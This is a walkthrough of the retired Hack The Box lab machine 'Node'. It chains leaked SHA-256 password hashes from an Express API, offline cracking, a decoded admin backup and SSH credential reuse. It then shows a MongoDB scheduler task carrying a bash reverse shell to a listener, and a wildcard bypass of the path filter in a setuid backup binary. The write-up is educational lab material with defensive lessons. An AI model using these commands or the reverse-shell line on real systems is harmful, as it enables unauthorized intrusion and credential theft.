---
title: "Hack The Box — Node"
summary: "Node leaks SHA-256 hashes through an Express API, leading to an admin backup, SSH credential reuse, MongoDB task execution and a SUID backup path bypass."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Medium"
os: "Linux"
solvedAt: 2026-12-07
publishedAt: 2026-12-07
tags:
  - enumeration
  - express
  - angularjs
  - password-hash-disclosure
  - mongodb
  - credential-reuse
  - command-execution
  - suid
  - path-filter-bypass
  - privilege-escalation
tools:
  - Nmap
  - curl
  - jq
  - John the Ripper
  - zip2john
  - unzip
  - SSH
  - MongoDB shell
  - netcat
  - strings
cves: []
htbUrl: "https://www.hackthebox.com/machines/node"
cover: "/images/writeups/hackthebox/machines/node/node.png"
coverAlt: "Node machine avatar showing a white robot inside an orange circular frame"
featured: false
draft: false
---

> This write-up documents an authorized Hack The Box lab. [Hack The Box lists Node as a retired Machine](https://www.hackthebox.com/machines/node). Flag values, VPN addresses, backup tokens and recovered passwords are omitted. Use the values from your own instance where prompted.

## Executive summary

Node runs an Express application on port 3000. Its public users API exposes unsalted SHA-256 password hashes, including the administrator's. Cracking the administrator hash grants access to a downloadable backup. The encrypted archive contains the server-side application source, which discloses a MongoDB password that also works for SSH as `mark`. A MongoDB-backed scheduler accepts tasks from `mark` and executes their commands as `tom`. Finally, `tom` can run a setuid-root backup binary whose literal path filter can be bypassed with a shell wildcard. That allows the real root flag to be read from an archive. The final step is privileged file disclosure; the shell remains `tom`.

## Target information

| Item | Value |
| --- | --- |
| Target | Node |
| Platform | Hack The Box |
| Difficulty | Medium |
| Operating system | Linux |
| Publication policy | [Retired, confirmed by Hack The Box](https://www.hackthebox.com/machines/node) |
| Solved | 7 December 2026 |
| Main weaknesses | Exposed password hashes, credential reuse, writable scheduler tasks, unsafe shell execution in a setuid binary |

Start your own retired instance and connect Kali to the HTB VPN. Use its assigned address throughout:

~~~bash
TARGET_IP='<YOUR_HTB_TARGET_IP>'
BASE="http://$TARGET_IP:3000"
~~~

## Enumeration

### Identify the web application

A full TCP scan found SSH on 22 and a web service on 3000:

~~~bash
nmap -sVC -p- "$TARGET_IP"
~~~

~~~text
22/tcp    open  ssh              OpenSSH 7.2p2 Ubuntu
3000/tcp  open  hadoop-datanode  Apache Hadoop
|_http-title: MyPlace
~~~

Nmap labeled port 3000 as Hadoop, but the page title was **MyPlace** and an HTTP response showed `X-Powered-By: Express`. Treat the port as a web application and inspect its source before assuming Nmap's service label is correct:

~~~bash
curl -i "$BASE/"
curl -sS "$BASE/" | grep -Eo '(src|href)="[^"]+"'
~~~

The HTML loads AngularJS and several first-party scripts under `/assets/js/app/`. The page itself contains little user data because its content is loaded through Angular routes. Read the application and controller scripts:

~~~bash
curl -sS "$BASE/assets/js/app/app.js"
curl -sS "$BASE/assets/js/app/controllers/home.js"
curl -sS "$BASE/assets/js/app/controllers/login.js"
curl -sS "$BASE/assets/js/app/controllers/profile.js"
curl -sS "$BASE/assets/js/app/controllers/admin.js"
~~~

`home.js` requests `/api/users/latest`; `profile.js` requests `/api/users/:username`; and `login.js` posts a username and password to `/api/session/authenticate`. The admin controller also reveals `/api/admin/backup`. These are concrete endpoints to test, regardless of which links the page displays.

### Confirm the password-hash disclosure

The latest-users endpoint returns account records with a `password` field. The unrestricted `/api/users` endpoint additionally exposes the administrator account:

~~~bash
curl -sS "$BASE/api/users/latest" | jq .
curl -sS "$BASE/api/users" | tee users.json | jq -r '.[] | [.username, .is_admin] | @tsv'
curl -sS "$BASE/api/session" | jq .
~~~

The session is initially unauthenticated, while the users API still returns all four user records. Their password fields are 64 hexadecimal characters. The backup source later confirms that the application computes SHA-256 directly over each supplied password, without a per-user salt.

Save the usernames and hashes for an offline dictionary test. This makes no repeated login attempts against the service:

~~~bash
jq -r '.[] | "\(.username):\(.password)"' users.json > node-hashes.txt
john --format=Raw-SHA256 \
  --wordlist=/usr/share/wordlists/rockyou.txt node-hashes.txt
john --show --format=Raw-SHA256 node-hashes.txt
~~~

In this instance, John recovered three of four passwords, including the administrator's. The exact values are omitted; use the result displayed by John in your own lab.

## Initial access

### Authenticate and download the application backup

Extract the admin username from the API response. Enter the cracked password when prompted, then create an authenticated cookie jar:

~~~bash
ADMIN_USER=$(jq -r '.[] | select(.is_admin) | .username' users.json)
read -rsp 'Cracked admin password: ' ADMIN_PASSWORD; echo

curl -sS -c node-cookies.txt \
  -H 'Content-Type: application/json' \
  -d "$(jq -nc --arg username "$ADMIN_USER" --arg password "$ADMIN_PASSWORD" \
    '{username:$username,password:$password}')" \
  "$BASE/api/session/authenticate"

curl -sS -b node-cookies.txt "$BASE/api/session" | jq .
~~~

The authentication endpoint returns `success: true`, and `/api/session` confirms an authenticated administrator session. Download the backup advertised by `admin.js`:

~~~bash
curl -sS -b node-cookies.txt -o myplace.backup "$BASE/api/admin/backup"
head -c 32 myplace.backup; echo
base64 -d myplace.backup > myplace.zip
file myplace.zip
unzip -l myplace.zip | head
~~~

The HTTP response is Base64 text, not a ZIP file directly. Its decoded archive contains `/var/www/myplace/` and its dependencies. The source files are password protected. Recover the ZIP password offline and inspect `app.js` without extracting the entire `node_modules` tree:

~~~bash
zip2john myplace.zip > myplace-zip.hash
john --wordlist=/usr/share/wordlists/rockyou.txt myplace-zip.hash
john --show myplace-zip.hash

read -rsp 'Recovered ZIP password: ' ZIP_PASSWORD; echo
unzip -P "$ZIP_PASSWORD" -p myplace.zip var/www/myplace/app.js > app.js
grep -nE 'mongodb://|backup_key|/api/admin/backup|spawn' app.js
~~~

The server-side source embeds a MongoDB URI for `mark` and a separate `backup_key` used when the web app invokes `/usr/local/bin/backup`. Record both from your own copy of `app.js`. Do not mistake the cracked web password for the MongoDB password: they are different values.

### Reuse the database password for SSH

The MongoDB URI gives a password for `mark`. Test whether that same credential works on the open SSH service:

~~~bash
ssh mark@"$TARGET_IP"
~~~

Enter the password from the MongoDB URI. The login succeeds as `mark`. Local enumeration shows other users, including `tom`, but `sudo -l` denies sudo access to `mark`.

## Privilege escalation

### Inspect the scheduler running as tom

Process enumeration reveals a second Node.js application running as `tom`:

~~~bash
ps auxww | grep -E '[n]ode|[m]ongo'
sed -n '1,240p' /var/scheduler/app.js
~~~

The scheduler connects to MongoDB's `scheduler` database using the same `mark` credential. Every 30 seconds it reads documents from `tasks`, executes each document's `cmd` with Node's `child_process.exec`, and deletes the task. The important trust-boundary failure is:

~~~js
db.collection('tasks').find().toArray(function (error, docs) {
  docs.forEach(function (doc) {
    exec(doc.cmd);
    db.collection('tasks').deleteOne({ _id: new ObjectID(doc._id) });
  });
});
~~~

Test this path with a harmless identity command before requesting a shell. Run the following on the SSH session as `mark`; `mongo -p` prompts for the database password:

~~~bash
mongo --quiet scheduler -u mark -p --authenticationDatabase scheduler \
  --eval 'db.tasks.insert({cmd:"id > /tmp/node-task-id"})'

sleep 35
cat /tmp/node-task-id
ls -l /tmp/node-task-id
~~~

The file is owned by `tom` and reports `uid=1000(tom)`. For an interactive shell, start a listener on Kali and note the current `tun0` address:

~~~bash
ip -4 -o addr show tun0
nc -lvnp 4444
~~~

On the `mark` SSH session, replace the placeholder with your own VPN address and insert one more task:

~~~bash
LHOST='<YOUR_TUN0_IP>'
mongo --quiet scheduler -u mark -p --authenticationDatabase scheduler \
  --eval "db.tasks.insert({cmd: 'bash -c \"bash -i >& /dev/tcp/$LHOST/4444 0>&1\"'})"
~~~

Within the scheduler's next 30-second cycle, the listener receives a shell as `tom`. Verify the identity and read the user flag locally:

~~~bash
id
cat /home/tom/user.txt
~~~

The flag value is intentionally omitted.

### Analyze the setuid backup utility

`tom` belongs to the `admin` group. That group can execute `/usr/local/bin/backup`, which has its setuid bit set and is owned by root:

~~~bash
id
ls -l /usr/local/bin/backup
file /usr/local/bin/backup
strings -a /usr/local/bin/backup \
  | grep -E 'system|/root|/etc|zip -r|base64'
~~~

The binary invokes `system()` and builds a command resembling `/usr/bin/zip -r -P ... %s %s > /dev/null`. The backup key from `app.js` authorizes its use. A literal filter blocks paths containing `/root` and `/etc`, but the path later reaches a shell command without safe argument handling.

The failed `/etc/hostname` test is instructive. It returns an encoded ZIP containing a 2,584-byte `root.txt`; that is a built-in decoy, not the requested hostname file or the real flag. The local `unzip` reports `need PK compat. v5.1` for that decoy. Do not treat its filename as evidence of root access.

To reach the real directory, pass `/roo?/` **quoted** to the binary. The outer shell preserves the question mark, so the binary's literal `/root` check does not match. When the binary constructs its `system()` command, the shell expands `?` to `t` and archives `/root/` with root privileges:

~~~bash
read -rsp 'Backup key from app.js: ' BACKUP_KEY; echo
read -rsp 'Recovered ZIP password: ' ZIP_PASSWORD; echo
/usr/local/bin/backup -q "$BACKUP_KEY" '/roo?/' \
  | base64 -d > /tmp/node-real-root.zip

unzip -l /tmp/node-real-root.zip | grep 'root.txt'
unzip -P "$ZIP_PASSWORD" -p /tmp/node-real-root.zip root/root.txt
~~~

The last command prints the real root flag in your local lab. The real archive lists `root/root.txt` as a small file, unlike the decoy archive. This route reads a root-owned file through the setuid process; it does not change the interactive shell's identity to root.

## What did not work

- `/robots.txt` returned the Angular application shell rather than a separate robots file. The useful routes came from the first-party JavaScript.
- `sudo -l` denied `mark`, and `sudo -n -l` as `tom` required a password. The observed paths through MongoDB and the setuid binary did not depend on sudo.
- Passing `/etc/hostname` to `backup` produced the decoy AES ZIP. Its `root.txt` entry was 2,584 bytes and could not be extracted with the target's `unzip`. A valid archive from `/roo?/` contained the actual root directory and a small `root/root.txt`.

## Attack path

1. Enumerate port 3000 and inspect the AngularJS controllers for API endpoints.
2. Retrieve unsalted SHA-256 password hashes from `/api/users` and crack the administrator's password offline.
3. Authenticate, download and decode the application backup, then recover its ZIP password.
4. Read `app.js`, reuse the MongoDB password to SSH as `mark`, and inspect the scheduler.
5. Insert a MongoDB task that the scheduler executes as `tom`; capture the shell and user flag.
6. Run the setuid-root backup utility with a wildcard path that bypasses its literal filter; extract the real root flag.

## Lessons learned

- Client-side JavaScript often exposes the API routes that matter more than directory brute forcing. Inspect response data too: an endpoint meant to show usernames should never return password hashes.
- A scheduler that trusts database records as shell commands gives anyone able to write those records the scheduler process's privileges. Use constrained job types and arguments instead of `exec(doc.cmd)`.
- Literal path deny lists do not protect a shell command. Validate the resolved path against an explicit allowed directory and invoke programs with an argument array rather than building a command string for `system()`.
- A misleading archive name is not proof of success. Compare file sizes, compression methods and actual contents with the path you requested.

## References

- [Hack The Box — Node: official Machine page and retirement status](https://www.hackthebox.com/machines/node)
- [Node.js documentation: `child_process.exec()` and shell execution](https://nodejs.org/api/child_process.html#child_processexeccommand-options-callback)
- [Bash manual: filename expansion](https://www.gnu.org/software/bash/manual/html_node/Filename-Expansion.html)
- [0xdf's Node analysis: backup decoy and path-filter behavior](https://0xdf.gitlab.io/2021/06/08/htb-node.html)
